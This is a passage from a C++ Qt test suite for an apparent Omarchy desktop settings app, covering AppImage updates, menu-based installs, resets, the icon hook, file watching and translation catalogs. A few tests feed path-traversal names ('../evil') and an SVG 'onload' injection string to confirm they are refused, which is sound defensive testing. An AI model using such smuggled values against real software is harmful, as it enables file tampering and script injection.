        const QString zsync = "curl -fsSL --proto =https --proto-redir =https --max-time 20 -r 0-4095 https://github.com/me/tool/releases/download/v2/Tool-2.0-x86_64.AppImage.zsync";
        sys.answer(zsync, "zsync: 0.6.2\nFilename: Tool-2.0-x86_64.AppImage\nURL: Tool-2.0-x86_64.AppImage\nSHA-1: 0123abcd\n\n" "\x01\x02" "binary");
        Store store(paths, sys.exec());
        QStringList command;
        // Without a check yet (from the command line), it checks first.
        QCOMPARE(store.appImageUpdateCommand(image, command), QString());
        command.clear();

        QVariantMap found = store.list("appimageUpdates").toMap().value(image).toMap();
        QCOMPARE(found.value("status").toString(), QString("available"));
        QCOMPARE(found.value("url").toString(), QString("https://github.com/me/tool/releases/download/v2/Tool-2.0-x86_64.AppImage"));
        QCOMPARE(store.appImageUpdateCommand(image, command), QString());
        QCOMPARE(command.first(), QString("omarchy-launch-floating-terminal-with-presentation"));
        QVERIFY(command.last().contains("sha1sum -c"));
        // The download can't be sent to plain http by a redirect either.
        QVERIFY(command.last().contains("curl -fL --proto =https --proto-redir =https "));
        for (const QString &call : sys.calls.filter(QRegularExpression("^curl ")))
            QVERIFY2(call.startsWith("curl -fsSL --proto =https --proto-redir =https "), qPrintable(call));
        QVERIFY(command.last().contains("'0123abcd  " + paths.home + "/Applications/.Tool.AppImage.part'"));

        // The same checksum as the file here: up to date.
        sys.answer(zsync, "SHA-1: " + sha1.toUtf8() + "\nURL: Tool-2.0-x86_64.AppImage\n\n");
        found = store.list("appimageUpdates").toMap().value(image).toMap();
        QCOMPARE(found.value("status").toString(), QString("current"));
        QVERIFY(!store.appImageUpdateCommand(image, command).isEmpty());

        // GitHub out of reach.
        sys.answer("curl -fsSL --proto =https --proto-redir =https --max-time 20 -H Accept: application/vnd.github+json https://api.github.com/repos/me/tool/releases/latest", "", 22);
        QCOMPARE(store.list("appimageUpdates").toMap().value(image).toMap().value("status").toString(), QString("unreachable"));
    }

    void defaultAppsOfferWhatIsInstalled() {
        QTemporaryDir dir;
        FakeSystem sys;
        // Installed is the command Omarchy's default-app scripts look for.
        for (const char *command : {"kitty", "subl", "zeditor", "firefox"}) {
            const QString path = dir.path() + "/bin/" + QString::fromUtf8(command);
            writeText(path, "#!/bin/sh\n");
            QFile::setPermissions(path, QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);
        }
        const QByteArray path = qgetenv("PATH");
        qputenv("PATH", (dir.path() + "/bin").toUtf8());
        Store store(pathsIn(dir), sys.exec());
        const QVariantMap apps = store.list("defaultApps").toMap();
        qputenv("PATH", path);
        QCOMPARE(apps.value("terminal").toStringList(), QStringList{"kitty"});
        QCOMPARE(apps.value("editor").toStringList(), (QStringList{"zed", "sublime_text"}));
        QCOMPARE(apps.value("browser").toStringList(), QStringList{"firefox"});
    }

    void appsAreInstalledAndRemovedOnlyTheMenusWay() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/omarchy/default/omarchy/omarchy-menu.jsonc",
                  "{\n"
                  "  \"install.browser.zen\": {\"label\":\"Zen\",\"action\":\"omarchy-install-browser zen\",\"disabled\":\"omarchy-pkg-present zen-browser-bin\"},\n"
                  "  \"remove.browser.zen\": {\"label\":\"Zen\",\"action\":\"omarchy-remove-browser zen\"},\n"
                  "  \"setup.default.agent.codex\": {\"label\":\"Codex\",\"action\":\"omarchy-default-agent codex\"},\n"
                  "  \"install.terminal.kitty\": {\"label\":\"Kitty\",\"action\":\"k\",\"disabled\":\"omarchy-pkg-present kitty\"},\n"
                  "  \"install.terminal.foot\": {\"label\":\"Foot\",\"action\":\"f\",\"disabled\":\"omarchy-pkg-present foot\"},\n"
                  "  \"install.browser\": {\"label\":\"Browser\"},\n"
                  "  \"learn.arch\": {\"label\":\"Arch\",\"action\":\"xdg-open https://wiki.archlinux.org\"}\n"
                  "}\n");
        // Kitty is the terminal in use.
        sys.answer("omarchy-default-terminal", "kitty\n");
        Store store(pathsIn(dir), sys.exec());
        QStringList command;
        QCOMPARE(store.softwareCommand("software.run", "install.browser.zen", command), QString());
        QCOMPARE(command, (QStringList{"bash", "-c", "omarchy-install-browser zen"}));
        command.clear();
        QCOMPARE(store.softwareCommand("software.run", "remove.browser.zen", command), QString());
        QCOMPARE(command.last(), QString("omarchy-remove-browser zen"));
        command.clear();
        QCOMPARE(store.softwareCommand("software.run", "setup.default.agent.codex", command), QString());
        QCOMPARE(command.last(), QString("omarchy-default-agent codex"));
        command.clear();
        QCOMPARE(store.softwareCommand("software.drop", "agent.codex", command), QString());
        // An agent mise installed comes out of mise, in a terminal.
        QCOMPARE(command.first(), QString("omarchy-launch-floating-terminal-with-presentation"));
        QVERIFY(command.last().contains("mise uninstall --all \"$agent_tool\""));
        QVERIFY(command.last().contains("set -- 'codex'"));
        // Only install and remove items, and only ones that do something.
        QVERIFY(!store.softwareCommand("software.run", "learn.arch", command).isEmpty());
        QVERIFY(!store.softwareCommand("software.run", "install.browser", command).isEmpty());
        QVERIFY(!store.softwareCommand("software.run", "install.nothing", command).isEmpty());

        command.clear();
        QCOMPARE(store.softwareCommand("software.drop", "terminal.foot", command), QString());
        QCOMPARE(command, (QStringList{"omarchy-launch-floating-terminal-with-presentation", "omarchy-pkg-drop 'foot'"}));
        // Not one the menu can remove itself, and never the terminal in use.
        QVERIFY(!store.softwareCommand("software.drop", "browser.zen", command).isEmpty());
        QVERIFY(!store.softwareCommand("software.drop", "nope", command).isEmpty());
        QVERIFY(store.softwareCommand("software.drop", "terminal.kitty", command).contains("default terminal"));
    }

    void aBrokenMenuFileIsLeftAlone() {
        QTemporaryDir dir;
        FakeSystem sys;
        const QString menu = dir.path() + "/config/omarchy/extensions/omarchy-menu.jsonc";
        writeText(menu, "[1, 2]\n");
        Store store(pathsIn(dir), sys.exec());
        QVERIFY(!store.act("menu.hide", {"learn"}).isEmpty());
        QCOMPARE(readText(menu), QString("[1, 2]\n"));
    }

    // ---- The last menu items: clock, laptop screen, fonts, reminders, ... --------------
    void menuLeftoversBehaveLikeTheMenu() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        // Toggles that only flip run only when the state differs.
        QCOMPARE(store.write("display.laptopScreen", true), QString());
        QVERIFY(!sys.calls.join("|").contains("omarchy-hyprland-monitor-internal toggle"));
        QCOMPARE(store.write("display.laptopScreen", false), QString());
        QVERIFY(sys.calls.contains("omarchy-hyprland-monitor-internal toggle"));
        QCOMPARE(store.write("display.mirror", true), QString());
        QVERIFY(sys.calls.contains("omarchy-hyprland-monitor-internal-mirror toggle"));
        sys.answer("omarchy-bar get omarchy.power showPercentage", "true");
        sys.calls.clear();
        QCOMPARE(store.write("bar.batteryPercentage", true), QString());
        QVERIFY(!sys.calls.join("|").contains("togglePercentage"));
        QCOMPARE(store.write("desktop.oneWindowRatio", true), QString());
        QVERIFY(sys.calls.contains("omarchy-hyprland-toggle single-window-aspect-ratio on"));
        // Every clock style the menu offers.
        QCOMPARE(store.write("general.clockFormat", "yyyy-MM-dd HH:mm"), QString());
        QCOMPARE(store.write("general.clockVerticalFormat", "HH\nmm"), QString());
        QVERIFY(sys.calls.contains("omarchy-bar set omarchy.clock verticalFormat HH\nmm"));
        // Fonts and terminals only from the menu's own list.
        QCOMPARE(store.terminalCommand("font:iosevka"),
                 (QStringList{"omarchy-install-font", "Iosevka", "ttf-iosevka-nerd", "Iosevka Nerd Font Mono"}));
        QVERIFY(store.terminalCommand("font:../evil").isEmpty());
        QCOMPARE(store.terminalCommand("hybridGpu"), (QStringList{"omarchy-toggle-hybrid-gpu"}));
        // Reminders, panels, and plugin copies are checked.
        QCOMPARE(store.act("reminder.set", {30, "Tea"}), QString());
        QVERIFY(sys.calls.contains("omarchy-reminder 30 Tea"));
        QVERIFY(store.act("reminder.set", {5000, ""}).contains("24 hours"));
        QVERIFY(store.act("summon", {"omarchy.anything"}).contains("Unknown panel"));
        QCOMPARE(store.act("summon", {"omarchy.wifiqr"}), QString());
        QVERIFY(sys.calls.contains("omarchy-shell shell summon omarchy.wifiqr"));
        QVERIFY(store.act("plugin.clone", {"someone.widget"}).contains("Omarchy's own"));
        QCOMPARE(store.act("plugin.clone", {"omarchy.clock"}), QString());
        QVERIFY(sys.calls.contains("omarchy-plugin-clone omarchy.clock"));
    }

    // ---- Restore Defaults ------------------------------------------------------------
    void panesGoBackToWhatOmarchyShips() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/omarchy/config/omarchy/shell.json", R"({"idle":{"screensaver":150,"lock":300},"dock":{"pinned":["foot"]}})");
        writeText(dir.path() + "/config/omarchy/shell.json", R"({"idle":{"screensaver":600,"lock":900}})");
        writeText(dir.path() + "/omarchy/default/hypr/input.lua", "local non_latin_layouts =\n  \" ara ru \"\n");
        sys.answer("hyprctl -j getoption input:kb_layout", R"({"str":"us,ara"})");
        sys.answer("hyprctl -j getoption input:kb_options", R"({"str":"compose:ralt"})");
        sys.answer("omarchy-bar get omarchy.clock format", "h:mm AP");
        Store store(pathsIn(dir), sys.exec());

        // What would change is listed first, with the value it goes back to.
        const QVariantList lock = store.defaultsFor("lock");
        QCOMPARE(lock.size(), 2);
        QCOMPARE(lock[0].toMap().value("default").toDouble(), 150.0);
        QCOMPARE(store.resetPane("lock"), QString());
        QCOMPARE(store.read("lock.screensaverAfter").toInt(), 150);
        QCOMPARE(store.read("lock.lockAfter").toInt(), 300);

        // Omarchy's keyboard options: Compose on Shift+Caps, and both Alts
        // to switch since Arabic can't type Latin.
        QCOMPARE(store.resetPane("keyboard"), QString());
        QCOMPARE(store.managedState().value("hypr").toObject().value("input:kb_options").toString(),
                 QString("omarchy:shift_caps_compose,grp:alts_toggle"));

        // The bar goes back through Omarchy's own reset; the clock too.
        QCOMPARE(store.resetPane("bar"), QString());
        QVERIFY(sys.calls.contains("omarchy-bar defaults"));
        QCOMPARE(store.resetPane("general"), QString());
        QVERIFY(sys.calls.contains("omarchy-bar set omarchy.clock format dddd HH:mm"));
        // Personal settings are never part of a reset.
        QVERIFY(!sys.calls.join("|").contains("hostnamectl set-hostname"));
        QVERIFY(store.managedState().value("hypr").toObject().value("input:kb_layout").isUndefined());
    }

    // ---- The app icon ----------------------------------------------------------------
    void iconFollowsTheThemeAndHooksThemeChanges() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("hyprctl -j getoption decoration:rounding", R"({"int":6})");
        writeText(dir.path() + "/state/omarchy/current/theme/colors.toml", "foreground = \"#112233\"\n");
        Paths paths = pathsIn(dir);
        paths.data = dir.path() + "/data";
        Store store(paths, sys.exec());
        QCOMPARE(store.writeThemedIcon(), QString());
        const QString svg = readText(dir.path() + "/data/icons/hicolor/scalable/apps/omasettings.svg");
        QVERIFY(svg.contains(R"(fill="#112233" fill-opacity="0.07")"));
        QVERIFY(svg.contains(R"(fill="#112233" fill-opacity="0.8")"));
        QVERIFY(svg.contains(R"(rx="64.0")"));
        // The hook goes in through Omarchy's own installer, once.
        QCOMPARE(store.ensureIconHook(), QString());
        QVERIFY(sys.calls.join("|").contains("omarchy-hook-install theme-set "));
        writeText(dir.path() + "/config/omarchy/hooks/theme-set.d/omasettings-icon", "x");
        sys.calls.clear();
        QCOMPARE(store.ensureIconHook(), QString());
        QVERIFY(!sys.calls.join("|").contains("omarchy-hook-install"));
        // A foreground that isn't a plain hex color never reaches the file:
        // the default color is drawn instead, or nothing at all.
        writeText(dir.path() + "/state/omarchy/current/theme/colors.toml", "foreground = \"red\\\" onload\"\n");
        store.writeThemedIcon();
        QVERIFY(!readText(dir.path() + "/data/icons/hicolor/scalable/apps/omasettings.svg").contains("onload"));
        writeText(dir.path() + "/state/omarchy/current/theme/colors.toml", "foreground = \"red\"\n");
        QVERIFY(store.writeThemedIcon().contains("isn't a color"));
    }

    // ---- The window's backend -------------------------------------------------------------
    void backendShowsChangesAndUndoesThem() {
        QTemporaryDir dir;
        auto sys = std::make_shared<FakeSystem>();
        auto store = std::make_shared<Store>(pathsIn(dir), sys->exec());
        Backend backend(store);
        backend.refresh("desktop.borderSize");
        QTRY_VERIFY(backend.values().contains("desktop.borderSize"));
        const QVariant before = backend.values().value("desktop.borderSize");

        backend.set("desktop.borderSize", 4);
        QCOMPARE(backend.values().value("desktop.borderSize"), QVariant(4)); // shown at once
        QVERIFY(backend.canUndo());
        QTRY_VERIFY(backend.busy().isEmpty());
        QCOMPARE(store->managedState().value("hypr").toObject().value("general:border_size").toInt(), 4);

        backend.undo();
        QTRY_VERIFY(backend.busy().isEmpty());
        QVERIFY(backend.canRedo());
        // Nothing was known before, so undo hands the option back.
        QVERIFY(!before.isValid());
        QVERIFY(!store->managedState().value("hypr").toObject().contains("general:border_size"));
    }

    // ---- Following changes made elsewhere ---------------------------------------------------
    void watchedPathsNameTheirSettings() {
        QTemporaryDir dir;
        const Paths p = pathsIn(dir);
        const QList<WatchRule> rules = StateWatcher::rules(p);
        const QStringList all{"notifications.doNotDisturb", "appearance.animations", "appearance.corners",
                              "desktop.gaps", "lock.lockAfter", "bar.batteryPercentage", "sound.outputVolume",
                              "keyboard.repeatRate", "desktop.borderSize"};
        QStringList ids, lists;
        StateWatcher::resolve(rules, all, p.state + "/omarchy/notifications/quiet.json", ids, lists);
        QCOMPARE(ids, QStringList{"notifications.doNotDisturb"});

        // A toggle's file appearing in its directory.
        ids.clear();
        StateWatcher::resolve(rules, all, p.state + "/omarchy/toggles/hypr/no-animations.lua", ids, lists);
        QVERIFY(ids.contains("appearance.animations"));
        QVERIFY(ids.contains("desktop.gaps"));
        QVERIFY(!ids.contains("notifications.doNotDisturb"));

        ids.clear();
        lists.clear();
        StateWatcher::resolve(rules, all, p.config + "/omarchy/shell.json", ids, lists);
        QVERIFY(ids.contains("lock.lockAfter"));
        QVERIFY(ids.contains("bar.batteryPercentage"));
        QVERIFY(lists.contains("bar"));

        ids.clear();
        StateWatcher::resolve(rules, {"software.miseDefaultTools"}, p.config + "/mise/miserc.toml", ids, lists);
        QCOMPARE(ids, QStringList{"software.miseDefaultTools"});

        // Something else beside a watched file is nothing.
        ids.clear();
        StateWatcher::resolve(rules, all, p.config + "/omarchy/other.json", ids, lists);
        QVERIFY(ids.isEmpty());
    }

    void hyprlandAndPulseEventsNameTheirSettings() {
        const QStringList all{"keyboard.repeatRate", "desktop.borderSize", "sound.outputVolume", "display.mirror",
                              "notifications.doNotDisturb"};
        QStringList ids, lists;
        StateWatcher::resolveHyprEvent("configreloaded>>", all, {"desktop.borderSize"}, ids, lists);
        QVERIFY(ids.contains("keyboard.repeatRate"));
        QVERIFY(ids.contains("desktop.borderSize"));
        QVERIFY(!ids.contains("sound.outputVolume"));
        QVERIFY(lists.contains("monitors"));

        ids.clear();
        lists.clear();
        StateWatcher::resolveHyprEvent("workspace>>3", all, {}, ids, lists);
        QVERIFY(ids.isEmpty() && lists.isEmpty());
        StateWatcher::resolveHyprEvent("monitorremoved>>HDMI-A-1", all, {}, ids, lists);
        QCOMPARE(lists, QStringList{"monitors"});

        ids.clear();
        lists.clear();
        StateWatcher::resolvePulseEvent("Event 'change' on sink-input #12", all, ids, lists);
        QVERIFY(ids.isEmpty());
        StateWatcher::resolvePulseEvent("Event 'change' on sink #56", all, ids, lists);
        QCOMPARE(ids, QStringList{"sound.outputVolume"});
        QVERIFY(lists.contains("sinks"));
    }

    // Do Not Disturb turned on with a keybinding shows while the window is open.
    void backendShowsChangesMadeElsewhere() {
        QTemporaryDir dir;
        const Paths p = pathsIn(dir);
        QDir().mkpath(p.state + "/omarchy/notifications");
        writeText(p.state + "/omarchy/notifications/quiet.json", "{\"dnd\":false}");
        auto sys = std::make_shared<FakeSystem>();
        sys->answer("omarchy-shell notifications isDnd", "off");
        Backend backend(std::make_shared<Store>(p, sys->exec()));
        backend.watch(false);
        backend.refresh("notifications.doNotDisturb");
        QTRY_COMPARE(backend.values().value("notifications.doNotDisturb"), QVariant(false));

        sys->answer("omarchy-shell notifications isDnd", "on");
        // The shell writes beside the file and renames it over.
        writeText(p.state + "/omarchy/notifications/quiet.json.tmp", "{\"dnd\":true}");
        QVERIFY(QFile::remove(p.state + "/omarchy/notifications/quiet.json"));
        QVERIFY(QFile::rename(p.state + "/omarchy/notifications/quiet.json.tmp",
                              p.state + "/omarchy/notifications/quiet.json"));
        QTRY_COMPARE(backend.values().value("notifications.doNotDisturb"), QVariant(true));

        // And written in place.
        sys->answer("omarchy-shell notifications isDnd", "off");
        writeText(p.state + "/omarchy/notifications/quiet.json", "{\"dnd\":false}   ");
        QTRY_COMPARE(backend.values().value("notifications.doNotDisturb"), QVariant(false));
    }

    void sameListAgainChangesNothing() {
        QTemporaryDir dir;
        auto sys = std::make_shared<FakeSystem>();
        Backend backend(std::make_shared<Store>(pathsIn(dir), sys->exec()));
        QSignalSpy spy(&backend, &Backend::listsChanged);
        backend.load("configFiles");
        QTRY_VERIFY(backend.busy().isEmpty());
        QCOMPARE(spy.count(), 1);
        backend.load("configFiles");
        QTRY_VERIFY(backend.busy().isEmpty());
        QCOMPARE(spy.count(), 1);
    }

    void backendReportsFailures() {
        QTemporaryDir dir;
        auto sys = std::make_shared<FakeSystem>();
        sys->answers.insert("powerprofilesctl set balanced", ProcResult{true, 1, {}, "No permission"});
        sys->answer("powerprofilesctl get", "performance");
        Backend backend(std::make_shared<Store>(pathsIn(dir), sys->exec()));
        backend.set("power.profile", "balanced");
        QTRY_COMPARE(backend.message(), QString("No permission"));
        QTRY_COMPARE(backend.values().value("power.profile").toString(), QString("performance"));
        QVERIFY(!backend.canUndo());
    }

    // ---- Theme and language -------------------------------------------------------------------
    void themeFallsBack() {
        QTemporaryDir dir;
        Theme theme(dir.path());
        QCOMPARE(theme.accent(), QString("#FFD60A"));
        QCOMPARE(theme.accentForeground(), QString("black"));
        QVERIFY(theme.dark());
        QCOMPARE(theme.textSize(), 12);
    }

    void themeReadsPaletteModeAndTextSize() {
        QTemporaryDir dir;
        writeText(dir.path() + "/theme/colors.toml", "mode = \"light\"\naccent = \"#112233\"\nbackground = \"#eff1f5\"\nbogus = \"nope\"\n");
        writeText(dir.path() + "/user-shell.toml", "[bar]\nbase-size = 99\n[font]\nbase-size = 15 # px\n");
        Theme theme(dir.path());
        QCOMPARE(theme.accent(), QString("#112233"));
        QCOMPARE(theme.accentForeground(), QString("white"));
        QVERIFY(!theme.dark());
        QCOMPARE(theme.colors().value("background").toString(), QString("#eff1f5"));
        QVERIFY(!theme.colors().contains("bogus"));
        QCOMPARE(theme.textSize(), 15);
    }

    void themeFollowsHyprlandRounding() {
        QTemporaryDir dir;
        const QString response = dir.filePath("response.json"), command = dir.filePath("hyprctl");
        writeText(command, "#!/bin/sh\ncat '" + response.toUtf8() + "'\n");
        QVERIFY(QFile::setPermissions(command, QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner));
        writeText(response, "{\"int\":0}");
        Theme theme(dir.path(), nullptr, command);
        QCOMPARE(theme.radius(), 0);
        writeText(response, "{\"int\":6}");
        QTRY_COMPARE(theme.radius(), 6);
    }

    void translatorFallsBackToEnglish() {
        QTemporaryDir dir;
        Translator translator(dir.path() + "/language", dir.path());
        QCOMPARE(translator.language(), QString("en"));
        QVERIFY(translator.translate("Main", "Save").isNull());
    }

    void translatorFollowsTheLanguageFile() {
        QTemporaryDir dir;
        writeText(dir.path() + "/language", "pt-BR\n");
        writeText(dir.path() + "/pt.json", R"({"Save": "Guardar", "Open": "Abrir"})");
        writeText(dir.path() + "/pt-BR.json", R"({"Save": "Salvar"})");
        Translator translator(dir.path() + "/language", dir.path());
        QCOMPARE(translator.translate("Main", "Save"), QString("Salvar"));
        QCOMPARE(translator.translate("Main", "Open"), QString("Abrir"));
    }

    void translatorPicksPluralForms() {
        QTemporaryDir dir;
        writeText(dir.path() + "/language", "ar\n");
        writeText(dir.path() + "/en.json", R"({"%n hours": {"one": "%n hour", "other": "%n hours"}})");
        writeText(dir.path() + "/ar.json", R"({"%n hours": {"zero": "z", "one": "o", "two": "t", "few": "f", "many": "m", "other": "x"}})");
        Translator translator(dir.path() + "/language", dir.path());
        QCOMPARE(translator.translate("Main", "%n hours", nullptr, 2), QString("t"));
        QCOMPARE(translator.translate("Main", "%n hours", nullptr, 11), QString("m"));
    }

    void translatorTellsAWordsUsesApart() {
        QTemporaryDir dir;
        writeText(dir.path() + "/language", "ar\n");
        writeText(dir.path() + "/ar.json", R"({"Installed": "heading", "Installed|status": "status", "Open": "open"})");
        Translator translator(dir.path() + "/language", dir.path());
        QCOMPARE(translator.translate("Main", "Installed", nullptr, -1), QString("heading"));
        QCOMPARE(translator.translate("Main", "Installed", "status", -1), QString("status"));
        QCOMPARE(translator.translate("Main", "Open", "verb", -1), QString("open"));
    }

    void shippedCatalogsAreValidJson() {
        for (const QString &file : QDir(QStringLiteral(SRCDIR) + "/../src/i18n").entryList({"*.json"})) {
            QJsonParseError error;
            QJsonDocument::fromJson(readText(QStringLiteral(SRCDIR) + "/../src/i18n/" + file).toUtf8(), &error);
            QVERIFY2(error.error == QJsonParseError::NoError, qPrintable(file + ": " + error.errorString()));
        }
    }

    // ---- Catalogs are complete --------------------------------------------------
    // ar.json holds every string Settings shows; every other catalog but
    // en.json (English plural forms only) has exactly its keys, keeps each
    // key's placeholders, and gives counted strings the forms its language
    // uses. tools/i18n.py checks the same and lists what a catalog lacks.

    static QJsonObject catalog(const QString &code) {
        return QJsonDocument::fromJson(readText(QStringLiteral(SRCDIR) + "/../src/i18n/" + code + ".json").toUtf8()).object();
    }

    static QStringList placeholders(const QString &text, bool countSpelledOut) {
        static const QRegularExpression re("%L?\\d|%n");
        QStringList out;
        for (auto it = re.globalMatch(text); it.hasNext();) {
            const QString p = it.next().captured();
            if (!(countSpelledOut && p == "%n"))
                out << p;
        }
        out.sort();
        return out;
    }

    static QString unescapeLiteral(QString s) {
        static const QRegularExpression codepoint("\\\\u\\{([0-9A-Fa-f]+)\\}");
        for (auto m = codepoint.match(s); m.hasMatch(); m = codepoint.match(s))
            s.replace(m.capturedStart(), m.capturedLength(), QString::fromUcs4(std::u32string(1, char32_t(m.captured(1).toUInt(nullptr, 16))).data(), 1));
        return s.replace("\\n", "\n").replace("\\\"", "\"").replace("\\'", "'").replace("\\\\", "\\");
    }

    void everySourceStringIsInTheReferenceCatalog() {
        const QJsonObject reference = catalog("ar");
        // A quoted literal: "((?:[^"\\]|\\.)*)"
        const QString lit = "\"((?:[^\"\\\\]|\\\\.)*)\"";
        const QRegularExpression qsTrCall("\\bqsTr\\(\\s*" + lit + "(?:\\s*,\\s*" + lit + ")?");
        const QRegularExpression qsTranslateCall("\\b(?:qsTranslate|QT_TRANSLATE_NOOP)\\(\\s*" + lit + "\\s*,\\s*" + lit);
        const QRegularExpression trCall("(?<![\\w.])tr\\(\\s*" + lit);
        static const QRegularExpression comment("(?m)^\\s*//.*$");
        QStringList missing;
        QDirIterator files(QStringLiteral(SRCDIR) + "/../src", {"*.qml", "*.cpp", "*.h"}, QDir::Files, QDirIterator::Subdirectories);
        while (files.hasNext()) {
            const QString text = readText(files.next()).remove(comment);
            for (auto it = qsTrCall.globalMatch(text); it.hasNext();) {
                const auto m = it.next();
                const QString key = unescapeLiteral(m.captured(1)) + (m.captured(2).isEmpty() ? "" : "|" + unescapeLiteral(m.captured(2)));
                if (!reference.contains(key)) missing << key;
            }
            for (auto it = qsTranslateCall.globalMatch(text); it.hasNext();)
                if (const QString key = unescapeLiteral(it.next().captured(2)); !reference.contains(key)) missing << key;
            for (auto it = trCall.globalMatch(text); it.hasNext();)
                if (const QString key = unescapeLiteral(it.next().captured(1)); !reference.contains(key)) missing << key;
        }
        // Setting labels are translated by qsTranslate("Setting", label).
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        for (const Setting &s : store.settings())
            if (!s.label.isEmpty() && !reference.contains(s.label)) missing << s.label;
        missing.removeDuplicates();
        QVERIFY2(missing.isEmpty(), qPrintable("Not in ar.json: " + missing.join(" | ")));
    }

    void shippedCatalogsAreComplete() {
        const QJsonObject reference = catalog("ar");
        const QStringList referenceKeys = reference.keys();
        for (const QString &file : QDir(QStringLiteral(SRCDIR) + "/../src/i18n").entryList({"*.json"})) {
            const QString code = file.chopped(5);
            if (code == "en")
                continue;
            const QJsonObject cat = catalog(code);
            QStringList problems;
            const QStringList catKeys = cat.keys();
            const QSet<QString> have(catKeys.begin(), catKeys.end()), want(referenceKeys.begin(), referenceKeys.end());
            for (const QString &k : want - have) problems << "missing " + k;
            for (const QString &k : have - want) problems << "extra " + k;

            // The forms this language's plural rule uses, and "other" as the fallback.
            QSet<QString> forms{"other"};
            for (long long n = 0; n <= 200; ++n) forms << Translator::pluralCategory(code, n);
            forms << Translator::pluralCategory(code, 1000000);

            for (const QString &key : referenceKeys) {
                if (!cat.contains(key)) continue;
                const QString source = key.section('|', 0, 0);
                const QJsonValue value = cat.value(key);
                if (reference.value(key).isObject()) {
                    const QJsonObject given = value.toObject();
                    const QStringList givenForms = given.keys();
                    if (!value.isObject() || QSet<QString>(givenForms.begin(), givenForms.end()) != forms) {
                        problems << key + ": wrong plural forms";
                        continue;
                    }
                    for (const QString &form : givenForms) {
                        // zero, one, and two may spell the count out ("a day").
                        const bool spelled = form == "zero" || form == "one" || form == "two";
                        if (given.value(form).toString().trimmed().isEmpty()
                            || placeholders(given.value(form).toString(), spelled) != placeholders(source, spelled))
                            problems << key + "[" + form + "]: empty or placeholders differ";
                    }
                } else if (!value.isString() || value.toString().trimmed().isEmpty()
                           || placeholders(value.toString(), false) != placeholders(source, false)) {
                    problems << key + ": empty or placeholders differ";
                }
            }
            QVERIFY2(problems.isEmpty(), qPrintable(file + ": " + QString::number(problems.size()) + " problems, e.g. "
                                                    + problems.mid(0, 5).join(" | ")));
        }
    }

    void everyCatalogIsBundled() {
        const QString qrc = readText(QStringLiteral(SRCDIR) + "/../src/resources.qrc");
        for (const QString &file : QDir(QStringLiteral(SRCDIR) + "/../src/i18n").entryList({"*.json"}))
            QVERIFY2(qrc.contains("<file alias=\"i18n/" + file + "\">i18n/" + file + "</file>"),
                     qPrintable(file + " is not in resources.qrc"));
    }

    // ---- Omarchy 4.6 features ---------------------------------------------------------
    void omarchy46IconSetsDockAndRegionSettings() {
        QTemporaryDir dir;
        FakeSystem sys;
        // Icon sets: built-in Papercraft + user-added Custom Icons + Original.
        writeText(dir.path() + "/omarchy/icons/papercraft/preview.png", "png");
        writeText(dir.path() + "/config/omarchy/icons/custom-icons/preview.png", "png");
        sys.answer("omarchy-icons-current", "Papercraft\n");
        sys.answer("omarchy-icons-list", "Papercraft\nCustom Icons\nOriginal\n");
        // Dock visibility & background.
        sys.answer("omarchy-dock visibility", "first-app\n");
        sys.answer("omarchy-dock background", "glassy\n");
        // Region formats & edition.
        sys.answer("omarchy-region-formats", "en-GB\n");
        sys.answer("omarchy-region-formats list", "en-US\tEnglish (US)\t1,234.56 · 12/31/2026\nen-GB\tEnglish (UK)\t1,234.56 · 31/12/2026\n");
        sys.answer("omarchy-region", "cn\n");
        sys.answer("omarchy-device-keyboard-toprow", "fnkeys\n");
        // Game Vibes git repo in ~/Games/vibes.
        QDir().mkpath(dir.path() + "/home/Games/vibes/snake/.git");
        // Stub executables so Store::launch finds them in m_paths.omarchy/bin.
        for (const char *bin : {"omarchy-launch-editor", "omarchy-system", "omarchy-restart-browser",
                                "omarchy-launch-floating-terminal-with-presentation",
                                "omarchy-setup-security-fingerprint"}) {
            const QString p = dir.path() + "/omarchy/bin/" + QString::fromUtf8(bin);
            writeText(p, "#!/bin/sh\n");
            QFile::setPermissions(p, QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);
        }

        Store store(pathsIn(dir), sys.exec());
        QStringList launched;
        store.setLauncher([&](const QString &prog, const QStringList &args) {
            launched << (QStringList{QFileInfo(prog).fileName()} + args).join(' ');
            return true;
        });

        // Icon sets list, set, install, remove.
        QCOMPARE(store.read("appearance.icons").toString(), QString("Papercraft"));
        const QVariantList icons = store.list("iconSets").toList();
        QCOMPARE(icons.size(), 3);
        QVERIFY(icons[0].toMap().value("current").toBool());
        QVERIFY(icons[0].toMap().value("stock").toBool());
        QVERIFY(!icons[0].toMap().value("custom").toBool());
        QVERIFY(icons[0].toMap().value("preview").toString().endsWith("/papercraft/preview.png"));
        QVERIFY(icons[1].toMap().value("custom").toBool());
        QVERIFY(!icons[1].toMap().value("stock").toBool());
        QVERIFY(icons[2].toMap().value("stock").toBool());
        QVERIFY(!icons[2].toMap().value("custom").toBool());
        QCOMPARE(store.write("appearance.icons", "Custom Icons"), QString());
        QVERIFY(sys.calls.contains("omarchy-icons-set Custom Icons"));
        QVERIFY(!store.write("appearance.icons", "../evil").isEmpty());
        QCOMPARE(store.act("icons.install", {"https://github.com/someone/my-icons"}), QString());
        QVERIFY(sys.calls.contains("omarchy-icons-install https://github.com/someone/my-icons"));
        QVERIFY(!store.act("icons.install", {"not-a-url"}).isEmpty());
        QCOMPARE(store.act("icons.remove", {"custom-icons"}), QString());
        QVERIFY(sys.calls.contains("omarchy-icons-remove custom-icons"));
        QVERIFY(!store.act("icons.remove", {"papercraft"}).isEmpty());

        // Dock visibility/background & Clear bar default, plus shell.json fallbacks.
        QCOMPARE(store.read("desktop.dockVisibility").toString(), QString("first-app"));
        QCOMPARE(store.write("desktop.dockVisibility", "hidden"), QString());
        QVERIFY(sys.calls.contains("omarchy-dock visibility hidden"));
        QCOMPARE(store.read("desktop.dockBackground").toString(), QString("glassy"));
        QCOMPARE(store.write("desktop.dockBackground", "none"), QString());
        QVERIFY(sys.calls.contains("omarchy-dock background none"));
        QCOMPARE(store.read("appearance.barBackground").toString(), QString("none"));
        // Fallback to shell.json when omarchy-dock produces no output (including legacy autohide).
